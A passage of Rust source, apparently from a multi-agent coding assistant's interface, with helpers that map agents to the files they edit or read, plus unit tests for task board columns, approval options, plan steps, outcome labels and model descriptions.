    pending_lines(set.files().iter().map(|file| (file.agents.as_slice(), file.counts)), agent)
}

fn pending_lines<'a>(files: impl IntoIterator<Item = (&'a [Arc<str>], Option<LineCounts>)>, agent: &str) -> usize {
    files
        .into_iter()
        .filter(|(agents, _)| agents.iter().any(|name| &**name == agent))
        .filter_map(|(_, counts)| counts)
        .map(|counts| counts.added + counts.removed)
        .sum()
}

/// An agent with changes to a file that nobody kept or undone yet: a tab's
/// role mark, the editor's inline changes.
#[derive(Clone)]
pub struct FileAgent {
    pub session: Entity<AgentSession>,
    /// The change set's name for it (the lead's name or a subagent's id).
    pub agent: Arc<str>,
    pub role: Role,
    /// `None` until the set has measured the file.
    pub counts: Option<LineCounts>,
    /// Its edit of the file is running right now.
    pub editing: bool,
}

/// Every agent of every task with pending changes to `path` (absolute).
pub fn agents_in_file(path: &Path, cx: &mut App) -> Vec<FileAgent> {
    let sessions: Vec<Entity<AgentSession>> = AgentStore::read_global(cx).sessions().to_vec();
    let mut found = Vec::new();
    for session in sessions {
        let set = change_set(&session, cx);
        let set = set.read(cx);
        let Some(file) = set.files().iter().find(|file| file.new_path.as_deref() == Some(path)) else {
            continue;
        };
        let s = session.read(cx);
        for agent in &file.agents {
            found.push(FileAgent {
                session: session.clone(),
                agent: agent.clone(),
                role: role_of(s, agent),
                counts: file.counts,
                editing: file.editing.as_ref() == Some(agent),
            });
        }
    }
    found
}

/// An agent in a file, for the file tree's role mark and its hover card:
/// one with changes to it nobody kept or undone yet, or one reading or
/// testing it right now (its latest tool call names the file).
#[derive(Clone)]
pub struct FileMark {
    /// Absolute.
    pub path: std::path::PathBuf,
    pub session: Entity<AgentSession>,
    /// The lead's name or a subagent's id.
    pub agent: Arc<str>,
    /// What the UI calls it ([`agent_name`]).
    pub name: SharedString,
    pub role: Role,
    /// Its pending changes to the file; `None` for a reader, and until the
    /// change set measured the file.
    pub counts: Option<LineCounts>,
    /// It changed the file (else it only reads or tests it).
    pub changed: bool,
    /// It is working right now.
    pub working: bool,
}

/// Every file an agent of a task is in, changers first, then readers.
pub fn file_marks(cx: &mut App) -> Vec<FileMark> {
    let sessions: Vec<Entity<AgentSession>> = AgentStore::read_global(cx).sessions().to_vec();
    let mut marks = Vec::new();
    let mut readers = Vec::new();
    for session in sessions {
        let set = change_set(&session, cx);
        let set = set.read(cx);
        let s = session.read(cx);
        let working = |agent: &str| match s.subagents().iter().find(|sub| &*sub.id == agent) {
            Some(sub) => matches!(sub.status, Status::Working | Status::NeedsYou),
            None => s.is_working(),
        };
        for file in set.files() {
            let Some(path) = &file.new_path else {
                continue;
            };
            for agent in &file.agents {
                marks.push(FileMark {
                    path: path.clone(),
                    session: session.clone(),
                    agent: agent.clone(),
                    name: agent_name(s, agent),
                    role: role_of(s, agent),
                    counts: file.counts,
                    changed: true,
                    working: file.editing.as_ref() == Some(agent) || working(agent),
                });
            }
        }
        // Reviewers and Testers at work name what they read or run.
        for sub in s.subagents() {
            let role = Role::of_agent(sub.agent.as_deref().unwrap_or("worker"));
            if role == Role::Worker || !matches!(sub.status, Status::Working | Status::NeedsYou) {
                continue;
            }
            if let Some(activity) = &sub.activity {
                readers.push((session.clone(), sub.id.clone(), SharedString::from(sub.name.clone()), role, activity.clone()));
            }
        }
    }
    if !readers.is_empty() {
        let mut paths: Vec<std::path::PathBuf> = Vec::new();
        if let Some(deps) = cx.try_global::<crate::panes::PaneDeps>() {
            let project = deps.project.read(cx);
            let root = project.root().to_path_buf();
            for (session, agent, name, role, activity) in readers {
                paths.clear();
                paths.extend(
                    project
                        .files()
                        .iter()
                        .filter(|file| names_file(&activity, file))
                        .map(|file| root.join(file.replace('/', std::path::MAIN_SEPARATOR_STR))),
                );
                for path in paths.drain(..) {
                    if marks.iter().any(|mark: &FileMark| mark.path == path && mark.agent == agent) {
                        continue;
                    }
                    marks.push(FileMark {
                        path,
                        session: session.clone(),
                        agent: agent.clone(),
                        name: name.clone(),
                        role,
                        counts: None,
                        changed: false,
                        working: true,
                    });
                }
            }
        }
    }
    marks
}

/// Whether a tool call's title (`Read crates/dove-git/src/watcher.rs`,
/// `Read watcher.rs`) names the project file `relative` (`/` separated):
/// one of its words is the file's path, or ends it after a `/`.
fn names_file(activity: &str, relative: &str) -> bool {
    activity
        .split(|c: char| c.is_whitespace() || matches!(c, '`' | '"' | '\'' | ',' | '(' | ')'))
        .map(|word| word.trim_end_matches(':').trim_start_matches("./"))
        .filter(|word| word.contains('.'))
        .any(|word| {
            let mut word = word.replace('\\', "/");
            // `watcher.rs:12:4` names the file.
            while let Some((head, tail)) = word.rsplit_once(':')
                && !tail.is_empty()
                && tail.bytes().all(|b| b.is_ascii_digit())
            {
                word = head.to_string();
            }
            relative == word
                || (relative.ends_with(&word) && relative[..relative.len() - word.len()].ends_with('/'))
                || (word.ends_with(relative) && word[..word.len() - relative.len()].ends_with('/'))
        })
}

#[cfg(test)]
mod file_mark_tests {
    use super::names_file;

    #[test]
    fn a_title_names_a_file_by_its_path_or_its_tail() {
        assert!(names_file("Read crates/dove-git/src/watcher.rs", "crates/dove-git/src/watcher.rs"));
        assert!(names_file("Read `src/watcher.rs`:12", "crates/dove-git/src/watcher.rs"));
        assert!(names_file("Read watcher.rs", "crates/dove-git/src/watcher.rs"));
        assert!(!names_file("Read xwatcher.rs", "crates/dove-git/src/watcher.rs"));
        assert!(!names_file("cargo test", "crates/dove-git/src/watcher.rs"));
        assert!(!names_file("Read src", "crates/dove-git/src/watcher.rs"));
        assert!(names_file("Read watcher.rs:12:4", "crates/dove-git/src/watcher.rs"));
        assert!(names_file(r"Read C:\code\dove\crates\dove-git\src\watcher.rs", "crates/dove-git/src/watcher.rs"));
    }
}

/// The task's plan as steps: the latest plan in its transcript (a step
/// whose agent finished is done, as the plan card counts it, whatever the
/// lead marked), else its agents' shared board. The step in progress waits
/// on you when the task does.
pub fn plan_steps(items: &[Item], agents: &[Subagent], board: &[dove_agents::BoardTask], needs_you: bool) -> Vec<StepState> {
    let active = if needs_you { StepState::Needs } else { StepState::Active };
    if items.iter().any(|item| matches!(item, Item::Plan { .. })) {
        return plan_rows(items, agents)
            .into_iter()
            .map(|row| {
                let finished = row.agent.and_then(|ix| agents.get(ix)).is_some_and(|agent| matches!(agent.status, Status::Done | Status::Exited));
                match row.status {
                    PlanStatus::Done => StepState::Done,
                    _ if finished => StepState::Done,
                    PlanStatus::InProgress => active,
                    PlanStatus::Pending => StepState::Todo,
                }
            })
            .collect();
    }
    board
        .iter()
        .filter(|task| task.status != TaskState::Dropped)
        .map(|task| match task.status {
            TaskState::Done => StepState::Done,
            TaskState::Claimed => active,
            TaskState::Open | TaskState::Dropped => StepState::Todo,
        })
        .collect()
}

/// How long ago, as cards print it: "now", "4m", "1h 12m", "3h"; `coarse`
/// drops the minutes past an hour (done tasks).
pub fn age(elapsed: Duration, coarse: bool) -> String {
    let minutes = elapsed.as_secs() / 60;
    match (minutes / 60, minutes % 60) {
        (0, 0) => "now".into(),
        (0, minutes) => format!("{minutes}m"),
        (hours, _) if hours >= 24 => format!("{}d", hours / 24),
        (hours, 0) => format!("{hours}h"),
        (hours, _) if coarse => format!("{hours}h"),
        (hours, minutes) => format!("{hours}h {minutes}m"),
    }
}

#[cfg(test)]
mod tests {
    use std::{sync::Arc, time::Duration};

    use dove_agents::{BoardTask, Item, ItemId, PlanEntry, PlanStatus, RunOutcome, Status, TaskState, ToolCall, ToolKind, ToolStatus};

    use super::{
        Answer, Column, Outcome, Pause, PlanRow, Role, aborted, age, belongs, column, failure, file_request, matches_words,
        model_note, option_for, pending_files, pending_lines, plan_rows, plan_steps, planned, provider_group, request_parts, spent,
        stopped, until_read, works_alone, alone_line, first_in, shared_folder_note, WORKING_ALONE, outcome_files,
    };
    use crate::changes::LineCounts;
    use crate::kit::StepState;

    /// A resumed team build reads what its whole run changed (ten files,
    /// most by workers and before the relaunch), not the one file its lead
    /// edited; a branch's own count still wins, and with no measured run
    /// the lead's edits are the count.
    #[test]
    fn a_resumed_runs_card_counts_its_whole_change() {
        assert_eq!(outcome_files(1, Some(10), None), 10);
        assert_eq!(Outcome::of(false, outcome_files(1, Some(10), None), false, false, false).label(), "Kept · 10 files");
        assert_eq!(outcome_files(3, Some(2), None), 3, "earlier turns' edits the last run didn't make");
        assert_eq!(outcome_files(1, None, None), 1);
        assert_eq!(outcome_files(1, Some(10), Some(4)), 4);
        assert_eq!(outcome_files(1, Some(10), Some(0)), 10);
    }

    /// Since its last prompt, a lead that edited a file or ran a command
    /// works alone; reading and searching is not yet working.
    #[test]
    fn a_lead_that_edits_or_runs_commands_works_alone() {
        let call = |kind: ToolKind| {
            Item::Tool(ToolCall {
                id: ItemId::from("t"),
                kind,
                title: String::new(),
                status: ToolStatus::Done,
                output: String::new(),
                locations: Vec::new(),
                diff: None,
                duration: None,
                card: None,
                input: None,
                exit: None,
            })
        };
        let user = || Item::User { id: ItemId::from("u"), text: "build it".into(), attachments: Vec::new() };
        assert!(!works_alone(&[user(), call(ToolKind::Read), call(ToolKind::Search)]));
        assert!(works_alone(&[user(), call(ToolKind::Read), call(ToolKind::Edit)]));
        assert!(works_alone(&[user(), call(ToolKind::Execute)]));
        assert!(!works_alone(&[call(ToolKind::Edit), user(), call(ToolKind::Read)]), "an earlier prompt's edits don't count");
        let running = |kind: ToolKind| match call(kind) {
            Item::Tool(call) => Item::Tool(ToolCall { status: ToolStatus::Running, ..call }),
            item => item,
        };
        // A lead running `sleep 45` says so, not "Planning".
        assert!(works_alone(&[user(), running(ToolKind::Execute)]));
        assert_eq!(alone_line(&[user(), running(ToolKind::Execute)], |_| None), "Running a command · no other agents");
        assert_eq!(alone_line(&[user(), call(ToolKind::Execute), running(ToolKind::Edit)], |_| None), "Editing files · no other agents");
        assert_eq!(alone_line(&[user(), call(ToolKind::Execute)], |_| None), WORKING_ALONE, "between steps");
        assert_eq!(alone_line(&[user(), call(ToolKind::Edit), running(ToolKind::Read)], |_| None), WORKING_ALONE);
        // One running for minutes names itself and its minutes: a server
        // started in the foreground, a stall, is plain to see.
        let serving = Item::Tool(ToolCall {
            status: ToolStatus::Running,
            input: Some(serde_json::json!({ "command": "cd web && npx vite preview --port 4173 --strictPort", "timeout": 900 })),
            ..match call(ToolKind::Execute) {
                Item::Tool(call) => call,
                _ => unreachable!(),
            }
        });
        let minutes = |m: u64| move |_: &ItemId| Some(Duration::from_secs(m * 60 + 5));
        assert_eq!(alone_line(&[user(), serving.clone()], minutes(3)), "Running `npx vite preview` for 3 min");
        assert_eq!(alone_line(&[user(), serving.clone()], |_| Some(Duration::from_secs(119))), "Running a command · no other agents");
        let titled = |title: &str| match call(ToolKind::Execute) {
            Item::Tool(call) => Item::Tool(ToolCall { status: ToolStatus::Running, title: title.into(), ..call }),
            item => item,
        };
        assert_eq!(alone_line(&[user(), titled("sleep 600")], minutes(10)), "Running `sleep 600` for 10 min");
        let long = format!("python3 {}", "x".repeat(60));
        assert_eq!(alone_line(&[user(), titled(&long)], minutes(2)), format!("Running `python3 {}…` for 2 min", "x".repeat(31)));
    }

    /// A task at work in the same folder shares its working tree; one on a
    /// branch of its own (its own folder) or one that ended doesn't.
    #[test]
    fn a_task_at_work_in_the_same_folder_shares_it() {
        let p = std::path::Path::new;
        let here = p("/code/redis-clone");
        let branch = p("/data/dove/task-trees/redis-clone-1a2b/task-x");
        assert_eq!(first_in(here, [(here, true, "Add AOF")]), Some("Add AOF"));
        assert_eq!(first_in(here, [(here, false, "Done before"), (branch, true, "On its branch")]), None);
        assert_eq!(first_in(here, [(branch, true, "On its branch"), (here, true, "Add AOF")]), Some("Add AOF"));
        assert!(shared_folder_note("Add AOF").contains("new branch"));
    }

    #[test]
    fn a_project_shows_its_own_tasks_and_not_another_projects() {
        let p = std::path::Path::new;
        let (root, trees) = (p("C:/code/dove"), p("C:/data/dove/task-trees/dove-1a2b3c4d"));
        let ours = |cwd: &str| belongs(Some(root), Some(trees), p(cwd));
        assert!(ours("C:/code/dove"));
        assert!(ours("C:/code/dove/crates/dove-git"), "a task started in a folder of the project");
        assert!(ours("C:/data/dove/task-trees/dove-1a2b3c4d/task-gutter"), "a task on a branch of its own");
        assert!(!ours("C:/Users/me/Desktop/Voxel Game Engine"), "another project's task");
        assert!(!ours("C:/code/dove-site"), "a folder that only starts with the project's name");
        assert!(belongs(None, None, p("C:/anywhere")), "no project open: every task");
    }

    #[test]
    fn lines_to_keep_count_only_the_agents_measured_files() {
        let worker: Arc<str> = "Worker1".into();
        let tester: Arc<str> = "Tester1".into();
        let both = [worker.clone(), tester.clone()];
        let counts = |added, removed| Some(LineCounts { added, removed });
        let files = [
            (std::slice::from_ref(&worker), counts(3, 1)),
            (both.as_slice(), counts(2, 0)),
            (std::slice::from_ref(&tester), counts(9, 9)),
            (std::slice::from_ref(&worker), None),
        ];
        assert_eq!(pending_lines(files.iter().cloned(), "Worker1"), 6);
        assert_eq!(pending_lines(files.iter().cloned(), "Tester1"), 20);
        assert_eq!(pending_lines(files.iter().cloned(), "Reviewer1"), 0);
    }

    #[test]
    fn a_task_waiting_on_you_needs_you_even_while_working() {
        assert_eq!(column(&Status::Working, true, true, 3, false), Column::NeedsYou);
        assert_eq!(column(&Status::NeedsYou, false, false, 0, false), Column::NeedsYou);
    }

    #[test]
    fn a_finished_task_with_pending_files_is_ready_until_reviewed() {
        assert_eq!(column(&Status::Done, false, false, 9, false), Column::ReadyToReview);
        assert_eq!(column(&Status::Done, false, false, 9, true), Column::Done);
        assert_eq!(column(&Status::Idle, false, false, 0, false), Column::Done);
    }

    #[test]
    fn a_working_agent_keeps_an_idle_lead_working() {
        assert_eq!(column(&Status::Idle, false, true, 2, false), Column::Working);
    }

    #[test]
    fn the_latest_plan_gives_the_steps_and_the_step_in_progress_waits_on_you() {
        let plan = |statuses: &[PlanStatus]| Item::Plan {
            id: ItemId::from("p"),
            entries: statuses.iter().map(|status| PlanEntry { text: String::new(), status: *status }).collect(),
        };
        let items = [
            plan(&[PlanStatus::InProgress]),
            plan(&[PlanStatus::Done, PlanStatus::InProgress, PlanStatus::Pending]),
        ];
        assert_eq!(plan_steps(&items, &[], &[], true), [StepState::Done, StepState::Needs, StepState::Todo]);
        assert_eq!(plan_steps(&items, &[], &[], false)[1], StepState::Active);
    }

    #[test]
    fn without_a_plan_the_board_gives_the_steps() {
        let task = |status: TaskState| BoardTask {
            id: "T-1".into(),
            title: String::new(),
            detail: None,
            status,
            claimed_by: None,
            note: None,
        };
        let board = [task(TaskState::Done), task(TaskState::Dropped), task(TaskState::Claimed), task(TaskState::Open)];
        assert_eq!(plan_steps(&[], &[], &board, false), [StepState::Done, StepState::Active, StepState::Todo]);
    }

    #[test]
    fn ages_read_like_the_cards() {
        assert_eq!(age(Duration::from_secs(20), false), "now");
        assert_eq!(age(Duration::from_secs(12 * 60), false), "12m");
        assert_eq!(age(Duration::from_secs(72 * 60), false), "1h 12m");
        assert_eq!(age(Duration::from_secs(72 * 60), true), "1h");
        assert_eq!(age(Duration::from_secs(180 * 60), false), "3h");
        assert_eq!(age(Duration::from_secs(30 * 24 * 3600), true), "30d");
    }

    fn agent(id: &str, kind: &str, task: &str, status: Status) -> dove_agents::Subagent {
        dove_agents::Subagent {
            id: id.into(),
            name: id.to_string(),
            task: task.to_string(),
            status,
            usage: Default::default(),
            role: None,
            model: None,
            activity: None,
            parent: None,
            agent: Some(kind.into()),
            node: None,
            isolated: false,
            ran_ms: None,
        }
    }

    fn plan(entries: &[(&str, PlanStatus)]) -> Item {
        Item::Plan {
            id: ItemId::from("p"),
            entries: entries.iter().map(|(text, status)| PlanEntry { text: text.to_string(), status: *status }).collect(),
        }
    }

    #[test]
    fn plan_steps_find_their_agents_by_role_or_by_task() {
        let agents = [
            agent("Tester1", "runner", "Cover 0 ms and very large values", Status::Idle),
            agent("Worker1", "worker", "Add gutter.debounce_ms and wire it in.\nDetails…", Status::Done),
            agent("Reviewer1", "reviewer", "Look it over", Status::NeedsYou),
            agent("Helper", "worker", "Rename the old setting", Status::Working),
        ];
        let items = [plan(&[
            ("Read GutterWatcher and the settings", PlanStatus::Done),
            ("Add gutter.debounce_ms and wire it in", PlanStatus::Done),
            ("Reviewer: Check the fallback order", PlanStatus::InProgress),
            ("cover 0 MS and very large values.", PlanStatus::Pending),
            ("Tester: Try it on a big file", PlanStatus::Pending),
        ])];
        let rows = plan_rows(&items, &agents);
        let row = |text: &str, status, agent, role| PlanRow { text: text.into(), status, agent, role };
        assert_eq!(
            rows,
            [
                row("Read GutterWatcher and the settings", PlanStatus::Done, None, None),
                row("Add gutter.debounce_ms and wire it in", PlanStatus::Done, Some(1), None),
                row("Check the fallback order", PlanStatus::InProgress, Some(2), Some(Role::Reviewer)),
                row("cover 0 MS and very large values.", PlanStatus::Pending, Some(0), None),
                // A role's step whose agent hasn't started keeps its role.
                row("Try it on a big file", PlanStatus::Pending, None, Some(Role::Tester)),
                // An agent no step names is a step of its own.
                row("Rename the old setting", PlanStatus::InProgress, Some(3), None),
            ]
        );
    }

    #[test]
    fn a_roles_step_not_started_waits_for_the_worker_or_the_agent_at_work() {
        let agents = [agent("Worker1", "worker", "Parse OSC 8 hyperlinks", Status::Working)];
        let items = [plan(&[
            ("Worker: Parse OSC 8 hyperlinks", PlanStatus::InProgress),
            ("Tester: Test the links", PlanStatus::Pending),
            ("Reviewer: Read it over", PlanStatus::Done),
        ])];
        let lines = planned(&items, &agents, None);
        assert_eq!(lines.len(), 1, "the Worker's step has its agent and the Reviewer's is done: {lines:?}");
        assert_eq!((lines[0].role, lines[0].activity.as_ref(), lines[0].working), (Role::Tester, "waits for Worker", false));
        // The plan's Worker it waits for, done or not, a Reviewer at work
        // or not (4315 and 7996: "Tester  after Worker").
        let idle = [agent("Worker1", "worker", "Parse OSC 8 hyperlinks", Status::Done)];
        assert_eq!(planned(&items, &idle, None)[0].activity.as_ref(), "waits for Worker");
        let reviewing = [agent("Worker1", "worker", "Parse OSC 8 hyperlinks", Status::Done), agent("Reviewer1", "reviewer", "Read it over", Status::Working)];
        assert_eq!(planned(&items, &reviewing, None)[0].activity.as_ref(), "waits for Worker");
        // No Worker in the plan: the lines still to keep, else the agent at
        // work; nothing at work, it reads as its step.
        let review = [plan(&[("Reviewer: Read it over", PlanStatus::InProgress), ("Tester: Test the links", PlanStatus::Pending)])];
        let reviewer = [agent("Reviewer1", "reviewer", "Read it over", Status::Working)];
        assert_eq!(planned(&review, &reviewer, None)[0].activity.as_ref(), "waits for Reviewer");
        assert_eq!(planned(&review, &reviewer, Some(Role::Worker))[0].activity.as_ref(), "waits for Worker");
        let quiet = [agent("Reviewer1", "reviewer", "Read it over", Status::Done)];
        assert_eq!(planned(&review, &quiet, None)[0].activity.as_ref(), "Test the links");
        // A finished agent's step is done, though the lead still has it in
        // progress (the plan card's "2 of 4 done").
        assert_eq!(plan_steps(&items, &idle, &[], false), [StepState::Done, StepState::Todo, StepState::Done]);
    }

    #[test]
    fn short_steps_dont_claim_an_agent_by_a_shared_start() {
        let agents = [agent("Worker1", "worker", "Fix the tests in the parser", Status::Working)];
        let rows = plan_rows(&[plan(&[("Fix", PlanStatus::Pending)])], &agents);
        assert_eq!(rows[0].agent, None);
        assert_eq!(rows[1].agent, Some(0));
    }

    #[test]
    fn a_failure_stops_the_task_once_nothing_else_works() {
        let failed = agent("Worker1", "worker", "a", Status::Failed("out of credits\nmore".into()));
        let busy = agent("Tester1", "runner", "b", Status::Working);
        assert_eq!(failure(&Status::Idle, &[failed.clone(), busy]), None);
        let found = failure(&Status::Idle, std::slice::from_ref(&failed)).unwrap();
        assert_eq!((found.who, found.agent.as_deref(), found.error.as_ref()), (Role::Worker, Some("Worker1"), "out of credits"));
        assert_eq!(failure(&Status::Working, &[failed]), None, "the lead still works");
        assert_eq!(failure(&Status::Failed("no key".into()), &[]).unwrap().agent, None);
    }

    #[test]
    fn answers_pick_the_requests_options() {
        use dove_agents::{Approval, ApprovalKind, ApprovalOption};
        let option = |id: &str, kind| ApprovalOption { id: id.into(), label: id.into(), kind };
        let mut approval = Approval {
            id: "a1".into(),
            title: "$ ls".into(),
            detail: None,
            tool: None,
            request: None,
            options: vec![
                option("allow", ApprovalKind::AllowOnce),
                option("allow-always", ApprovalKind::AllowAlways),
                option("deny", ApprovalKind::RejectOnce),
            ],
        };
        assert_eq!(option_for(&approval, Answer::Allow).as_deref(), Some("allow"));
        assert_eq!(option_for(&approval, Answer::AlwaysAllow).as_deref(), Some("allow-always"));
        assert_eq!(option_for(&approval, Answer::Deny).as_deref(), Some("deny"));
        // A dangerous command offers no session grant.
        approval.options.remove(1);
        assert_eq!(option_for(&approval, Answer::AlwaysAllow).as_deref(), Some("allow"));
    }

    #[test]
    fn requests_read_as_their_cards_say_them() {
        let run = request_parts("[Reviewer1] $ cargo test -p dove-git gutter::", None);
        assert_eq!((run.agent.as_deref(), run.verb), (Some("Reviewer1"), "wants to run"));
        assert_eq!(run.command.as_deref(), Some("cargo test -p dove-git gutter::"));
        let detailed = request_parts("$ cargo test", Some("cargo test -p dove-git\n(in crates/)"));
        assert_eq!((detailed.agent, detailed.command.as_deref()), (None, Some("cargo test -p dove-git\n(in crates/)")));
        let delete = request_parts("[Worker1] Delete 3 old files in crates/dove/src/settings_v1/", None);
        assert_eq!((delete.verb, delete.subject.as_deref()), ("wants to delete", Some("3 old files in crates/dove/src/settings_v1/")));
        let edit = request_parts("[Worker1] edit: crates/a.rs +2 more", None);
        assert_eq!((edit.verb, edit.subject.as_deref()), ("wants to edit", Some("crates/a.rs +2 more")));
        // The call's arguments say what it does to which files (6110).
        let files = r#"{"files":[{"op":"delete","path":"crates/dove/src/settings_v1/mod.rs"},{"op":"delete","path":"crates/dove/src/settings_v1/migrate.rs"},{"op":"delete","path":"crates/dove/src/settings_v1/defaults.rs"}]}"#;
        let delete = request_parts("[Worker1] edit: crates/dove/src/settings_v1/mod.rs +2 more", Some(files));
        assert_eq!((delete.verb, delete.subject.as_deref()), ("wants to delete", Some("3 files in crates/dove/src/settings_v1/")));
        assert_eq!(file_request(r#"{"files":[]}"#), None);
        assert_eq!(file_request(r#"{"path":"src\\a.rs","op":"move","to":"src/b.rs"}"#), Some(("move", "src/a.rs".to_string())));
        assert_eq!(request_parts("Use the network?", None).verb, "asks");
    }

    #[test]
    fn time_and_cost_read_like_the_plan_card() {
        assert_eq!(spent(Duration::from_secs(6 * 60 + 5), Some(0.4061)), "6m · $0.41");
        assert_eq!(spent(Duration::from_secs(10), None), "<1m");
    }

    #[test]
    fn outcomes_say_what_became_of_a_task() {
        assert_eq!(Outcome::Kept { files: 4 }.label(), "Kept · 4 files");
        assert_eq!(Outcome::Kept { files: 1 }.label(), "Kept · 1 file");
        assert_eq!(Outcome::Answered.label(), "Answered");
        assert_eq!(Outcome::of(false, 6, true, false, false).label(), "Merged · 6 files");
        assert_eq!(Outcome::of(false, 2, true, true, false).label(), "Undone · 2 files", "undoing wins over merging");
        assert_eq!(Outcome::of(true, 0, false, false, false), Outcome::Answered);
        // An answer that never changed a file can't be undone.
        assert_eq!(Outcome::of(true, 0, false, true, false), Outcome::Answered);
        assert_eq!(Outcome::of(false, 0, false, false, false), Outcome::Done);
        // Work only on its own branch isn't kept anywhere yet; merged, it is.
        assert_eq!(Outcome::of(false, 12, false, false, true).label(), "On its branch · 12 files");
        assert_eq!(Outcome::of(false, 12, true, false, false).label(), "Merged · 12 files");
        assert_eq!(Outcome::of(false, 12, false, true, false).label(), "Undone · 12 files", "discarded");
    }

    /// A task whose work is all committed on its own branch (nothing left in
    /// its change set) is ready to review until merged.
    #[test]
    fn work_only_on_a_tasks_branch_is_ready_to_review() {
        let branch = crate::shell::branches::TaskBranch { branch: "task/tiny".into(), base: "main".into(), commits: 1, uncommitted: 0, files: 12, added: 300, removed: 0, left_out: None };
        let pending = pending_files(Some(0), 12, Some(&branch));
        assert_eq!(column(&Status::Done, false, false, pending, false), Column::ReadyToReview);
        assert_eq!(column(&Status::Done, false, false, pending_files(Some(0), 12, None), false), Column::Done, "merged or on no branch");
        assert_eq!(column(&Status::Done, false, false, pending, true), Column::Done, "reviewed");
    }

    /// A branch task that stops before its branch is read stays in Working
    /// until the read, then moves straight to Ready to review, which is
    /// announced; through Done first it wouldn't be.
    #[test]
    fn a_branch_task_stopped_before_its_branch_is_read_still_announces_ready() {
        use crate::notify::sources::{Event, event};
        let branch = crate::shell::branches::TaskBranch { branch: "task/tiny".into(), base: "main".into(), commits: 1, uncommitted: 0, files: 12, added: 300, removed: 0, left_out: None };
        let working = until_read(column(&Status::Working, false, true, 0, false), false);
        let stopped = until_read(column(&Status::Done, false, false, pending_files(Some(0), 12, None), false), true);
        assert_eq!(stopped, Column::Working, "not Done before its branch is read");
        let read = until_read(column(&Status::Done, false, false, pending_files(Some(0), 12, Some(&branch)), false), false);
        assert_eq!(read, Column::ReadyToReview);
        assert_eq!(event(Some((working, false)), (stopped, false)), None);
        assert_eq!(event(Some((stopped, false)), (read, false)), Some(Event::Ready));
        assert_eq!(event(Some((Column::Done, false)), (read, false)), None, "what Done first would have said");
        // Read with nothing on its branch, it is done; other columns stand.
        assert_eq!(until_read(Column::Done, false), Column::Done);
        assert_eq!(until_read(Column::NeedsYou, true), Column::NeedsYou);
        assert_eq!(until_read(Column::ReadyToReview, true), Column::ReadyToReview);
    }

    #[test]
    fn a_stopped_run_reads_as_stopped_not_done() {
        let stopped_run = Some(&RunOutcome::Stopped);
        // The run of F13: stopped, its lead idle, its agents aborted.
        assert!(stopped(&Status::Idle, stopped_run));
        assert!(stopped(&Status::Failed("Both workers are still running".into()), stopped_run));
        // Going on again, or cut off by dove's closing (Resume shows), it isn't.
        assert!(!stopped(&Status::Working, stopped_run));
        assert!(!stopped(&Status::Interrupted, stopped_run));
        assert!(!stopped(&Status::Idle, Some(&RunOutcome::Success)));
        assert!(!stopped(&Status::Done, None));
        assert_eq!(Outcome::Stopped { files: 0 }.label(), "Stopped");
        assert_eq!(Outcome::Stopped { files: 8 }.label(), "Stopped · 8 files");
        assert!(aborted(&Status::Failed("Aborted.".into())));
        assert!(!aborted(&Status::Failed("tests fail".into())));
    }

    #[test]
    fn a_search_needs_every_word_somewhere() {
        let lines = || ["gutter debounce".to_string(), "Worker 4 lines to keep".to_string()].into_iter();
        assert!(matches_words(lines(), "Debounce worker"));
        assert!(!matches_words(lines(), "debounce tester"));
        assert!(matches_words(lines(), "  "));
    }

    #[test]
    fn models_are_grouped_and_described() {
        assert_eq!(provider_group("anthropic", "https://api.anthropic.com"), "Anthropic");
        assert_eq!(provider_group("fake", "http://127.0.0.1:5000/v1"), "On this machine");
        assert_eq!(provider_group("mistral", "https://api.mistral.ai"), "Mistral");
        assert_eq!(model_note("anthropic", "claude-opus-5-5", ""), "hard problems");
        assert_eq!(model_note("anthropic", "claude-haiku-5", ""), "quick questions");
        assert_eq!(model_note("ollama", "qwen3-coder:32b", "http://localhost:11434"), "Ollama · free");
        assert_eq!(model_note("openai", "gpt-5.5-codex", ""), "via API key");
    }

    #[test]
    fn resuming_all_resumes_agents_paused_one_by_one_as_the_runtime_does() {
        let mut pause = Pause::default();
        pause.hold(Some("Worker"));
        pause.hold(Some("Worker"));
        assert_eq!(pause.agents.len(), 1);
        assert!(pause.holds("Worker") && !pause.holds("Tester"));
        pause.hold(None);
        assert!(pause.holds("Tester"));
        pause.release(Some("Worker"));
        assert!(pause.holds("Worker"), "one agent can't be resumed out of Pause all");
        pause.release(None);
        assert!(pause.is_empty());
    }

    #[test]
    fn activities_read_as_what_the_agent_does() {
        use super::short_activity;
        assert_eq!(short_activity("$ cargo test -p dove-git gutter::"), "running cargo test");
        assert_eq!(short_activity("$ ./bench.sh --runs 10"), "running ./bench.sh");
        assert_eq!(short_activity("edit: crates/dove-terminal/src/vt/parser.rs"), "editing vt/parser.rs");
        assert_eq!(short_activity("edit: crates/dove-ui/src/tree.rs"), "editing tree.rs");
        assert_eq!(short_activity("write: crates/a/b.rs +2 more"), "editing a/b.rs +2 more");
        assert_eq!(short_activity("read: Cargo.toml"), "reading Cargo.toml");
        assert_eq!(short_activity("search: \"walk\" in src"), "searching for walk");
        assert_eq!(short_activity("Benchmarking tree.rs, run 7 of 10"), "benchmarking tree.rs, run 7 of 10");
        assert_eq!(short_activity("PR #42 notes"), "PR #42 notes");
        assert_eq!(short_activity("plan: x"), "plan: x");
    }

    #[test]
    fn a_local_model_reads_as_people_write_it() {
        assert_eq!(super::local_name("llama3.3:70b"), "llama 3.3 70B");
        assert_eq!(super::local_name("qwen2.5-coder:latest"), "qwen 2.5-coder");
        assert_eq!(super::local_name("mistral"), "mistral");
        assert_eq!(super::local_name("gemma3:4b-it-q4"), "gemma 3 4b-it-q4");
    }

    #[test]
    fn a_task_cut_off_by_quitting_needs_you() {
        assert_eq!(column(&Status::Interrupted, false, false, 3, false), Column::NeedsYou, "not Ready to review");
        assert_eq!(column(&Status::Interrupted, false, false, 0, false), Column::NeedsYou, "not Done");
    }

    #[test]
    fn a_reopened_chat_comes_back_on_the_mode_it_kept_and_else_on_ask() {
        use super::Permission;
        assert_eq!(Permission::of_kept(Some("yolo")), Permission::AlwaysAllow);
        assert_eq!(Permission::of_kept(Some("write")), Permission::Ask);
        assert_eq!(Permission::of_kept(Some("ask")), Permission::Ask);
        assert_eq!(Permission::of_kept(None), Permission::Ask, "kept none: Ask, not the default");
        assert_eq!(Permission::of_kept(Some("sometimes")), Permission::Ask);
    }

    #[test]
    fn a_worker_cut_off_by_a_stop_is_no_failure() {
        let stopped = agent("Worker1", "worker", "a", Status::Failed("Aborted.".into()));
        assert_eq!(failure(&Status::Idle, std::slice::from_ref(&stopped)), None, "Stop, keep changes: not Needs you");
